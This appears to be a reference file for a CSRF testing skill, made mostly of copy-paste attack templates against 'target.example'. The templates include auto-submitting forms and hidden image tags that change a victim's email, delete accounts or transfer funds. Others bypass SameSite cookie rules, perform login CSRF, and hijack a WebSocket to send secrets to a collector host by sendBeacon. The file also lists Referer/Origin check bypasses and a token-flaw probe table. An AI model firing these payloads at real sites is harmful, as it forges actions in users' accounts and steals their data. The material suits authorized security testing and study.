# CSRF PoC Arsenal — `godmode-csrf`

Exhaustive, copy-paste PoC templates and token-flaw probes. **Authorized testing only** — host on infrastructure you control, fire only at test accounts you own, never deliver to a real user. `SKILL.md` carries the curated subset and methodology; this file is the long tail.

Legend: replace `target.example` / field names with the real request; `evil.test` / `collector.your-lab.test` are hosts you control.

---

## 1. GET-based CSRF (state change reachable via GET — a bug in itself)

```html
<!-- image/resource load fires on page view, no click needed -->
<img src="https://target.example/account/email?email=attacker@evil.test" style="display:none">
<!-- or a prefetch / link the victim is lured to click -->
<a href="https://target.example/account/delete?confirm=1">Claim your prize</a>
<!-- or top-level redirect -->
<script>location="https://target.example/transfer?to=attacker&amount=1";</script>
```

## 2. POST form — form-urlencoded (the staple)

```html
<form action="https://target.example/account/email" method="POST" id="f">
  <input type="hidden" name="email" value="attacker@evil.test">
  <input type="hidden" name="_other" value="keepdefaults">
</form>
<script>document.getElementById('f').submit();</script>
```

Hardcode a stolen-from-your-own-session token here when the token is **not tied to the session**:

```html
  <input type="hidden" name="csrf" value="TOKEN_FROM_ATTACKER_SESSION">
```

## 3. JSON endpoints via "simple" content types (no preflight)

Only `application/x-www-form-urlencoded`, `multipart/form-data`, and `text/plain` are sent by a form without a CORS preflight. Use them when the server parses JSON regardless of `Content-Type`.

```html
<!-- text/plain: craft the body so the whole thing is valid JSON -->
<form action="https://target.example/api/account" method="POST" enctype="text/plain">
  <input name='{"email":"attacker@evil.test","ignore":"' value='"}'>
</form>
<script>document.forms[0].submit();</script>
<!-- Body => {"email":"attacker@evil.test","ignore":"="} -->

<!-- multipart: some frameworks bind multipart parts into the same DTO as JSON -->
<form action="https://target.example/api/account" method="POST" enctype="multipart/form-data">
  <input name="email" value="attacker@evil.test">
</form>
<script>document.forms[0].submit();</script>

<!-- form-urlencoded against a JSON API that tolerates it -->
<form action="https://target.example/api/account" method="POST">
  <input name="email" value="attacker@evil.test">
</form>
```

## 4. fetch / XHR (only when a custom header isn't required, or CORS is permissive)

```javascript
// Works cross-site ONLY if the endpoint needs no custom header (simple request) OR CORS reflects
// your origin with credentials. Otherwise preflight blocks it.
fetch('https://target.example/api/account', {
  method:'POST', credentials:'include',
  headers:{'Content-Type':'text/plain'},          // keep it a "simple" header to avoid preflight
  body:'{"email":"attacker@evil.test"}'
});
// Navigator beacon fire-and-forget (no response read needed):
navigator.sendBeacon('https://target.example/track', new Blob(['x=1'],{type:'text/plain'}));
```

## 5. SameSite=Lax default — 2-minute POST window (browser-version-sensitive; verify live)

```html
<!-- Step 1: (re)issue the attributeless session cookie to open/refresh the window -->
<script>
  const refresh = window.open('https://target.example/sso/login-refresh'); // or any Set-Cookie endpoint
  // Step 2: within the window, perform a TOP-LEVEL navigation POST (not fetch)
  setTimeout(() => { document.getElementById('f').submit(); }, 2000);
</script>
<form id="f" action="https://target.example/account/email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.test">
</form>
```

Conditions: cookie has **no** `SameSite` attribute (defaults to Lax, historically eligible for the grace period); the forged request is a **top-level navigation POST**. Explicit `SameSite=Lax` does **not** qualify. This is a Chromium-only behaviour (Firefox and Safari have no Lax-by-default); the Chromium SameSite FAQ calls it temporary, so confirm on the target's real Chrome build.

## 6. SameSite=Strict bypass — on-site client-side redirect gadget

```text
# Gadget: a page on target.example that does JS location = '/something/' + userInput
# Point it (via traversal/encoding) at the state-changing endpoint; the follow-up request is
# same-site, so Strict cookies are sent:
https://target.example/post/comment/confirmation?postId=../../account/email%3Femail=attacker@evil.test
```

Chain it with the delivery form so the final mutating request lands. Works for **client-side** (JS) redirects, not HTTP 3xx.

## 7. SameSite=Strict bypass — sibling-domain XSS / CSWSH

```javascript
// Run on any *.target.example you can execute JS on (XSS or subdomain takeover). Requests from
// here are same-site, so Strict cookies ride along. Also the standard route to cross-site
// WebSocket hijacking (CSWSH):
const ws = new WebSocket('wss://target.example/ws');   // cookie sent (same-site context)
ws.onopen = () => ws.send('{"action":"readSecrets"}');
ws.onmessage = e => navigator.sendBeacon('https://collector.your-lab.test/x', e.data);
```

## 8. Login CSRF (sign the victim into the attacker's account)

```html
<form action="https://target.example/login" method="POST">
  <input type="hidden" name="username" value="attacker-account">
  <input type="hidden" name="password" value="attacker-password">
</form>
<script>document.forms[0].submit();</script>
<!-- Victim is now in the attacker's account; anything they save (card, uploads, searches) lands there. -->
```

## 9. Flash/legacy and content-type edge cases

```text
- application/json tolerated from a <form> is impossible natively; only via fetch (preflight).
- Some WAF/proxies strip Origin on server-side proxied requests -> the "Origin only when present"
  check then passes with no Origin at all.
- Older stacks accepting ?_method=PUT/DELETE override (Rails/Laravel/Symfony) let a POST form
  forge PUT/DELETE/PATCH routes:
```

```html
<form action="https://target.example/api/account" method="POST">
  <input type="hidden" name="_method" value="DELETE">
</form>
```

---

## 10. Token-validation probe matrix (run each; every "accepted" is a distinct finding)

| # | Probe | What acceptance proves |
|---|---|---|
| 1 | Remove the token parameter entirely | Token only validated *if present* |
| 2 | Send empty token (`csrf=`) | Empty token accepted |
| 3 | Reuse **another user's** valid token | Token not tied to session |
| 4 | Reuse a token from **your own** session in the victim PoC | Same (global token) — directly weaponizable |
| 5 | POST → GET method downgrade, params in query | Token checked only on POST |
| 6 | Swap token for one of equal length/format (random) | Only length/format validated |
| 7 | Static token across sessions / predictable token | Guessable/replayable |
| 8 | Double-submit cookie: set cookie + body to a value you control (via subdomain) | Unsigned double-submit forgeable |
| 9 | Token in a URL that leaks via Referer/logs | Token disclosure → replay |
| 10 | Delete the token's backing session field but keep the cookie | Server-side token state not enforced |

Fetch-and-replay helper (token not tied to session):

```javascript
// From the ATTACKER's own authenticated session, read a token and bake it into the PoC.
fetch('https://target.example/account', {credentials:'include'})
  .then(r=>r.text())
  .then(h=>{ const t = h.match(/name="csrf" value="([^"]+)"/)[1];
             /* inject t into the delivered form */ });
```

## 11. Referer / Origin check bypasses

```text
Server behavior                               Bypass
---------------------------------------------  ---------------------------------------------
Allows when Referer absent                     <meta name="referrer" content="no-referrer">
Referer must CONTAIN target.example            https://target.example.attacker.test/poc
                                               https://attacker.test/?x=target.example
Referer must START WITH https://target.example https://target.example.attacker.test/
Origin checked only when present               (some proxies drop Origin) — or HTTP downgrade
Checks only the host, not the scheme           http:// downgrade where mixed content allowed
```

Always confirm the exact comparator empirically — full-origin equality defeats all of the above.
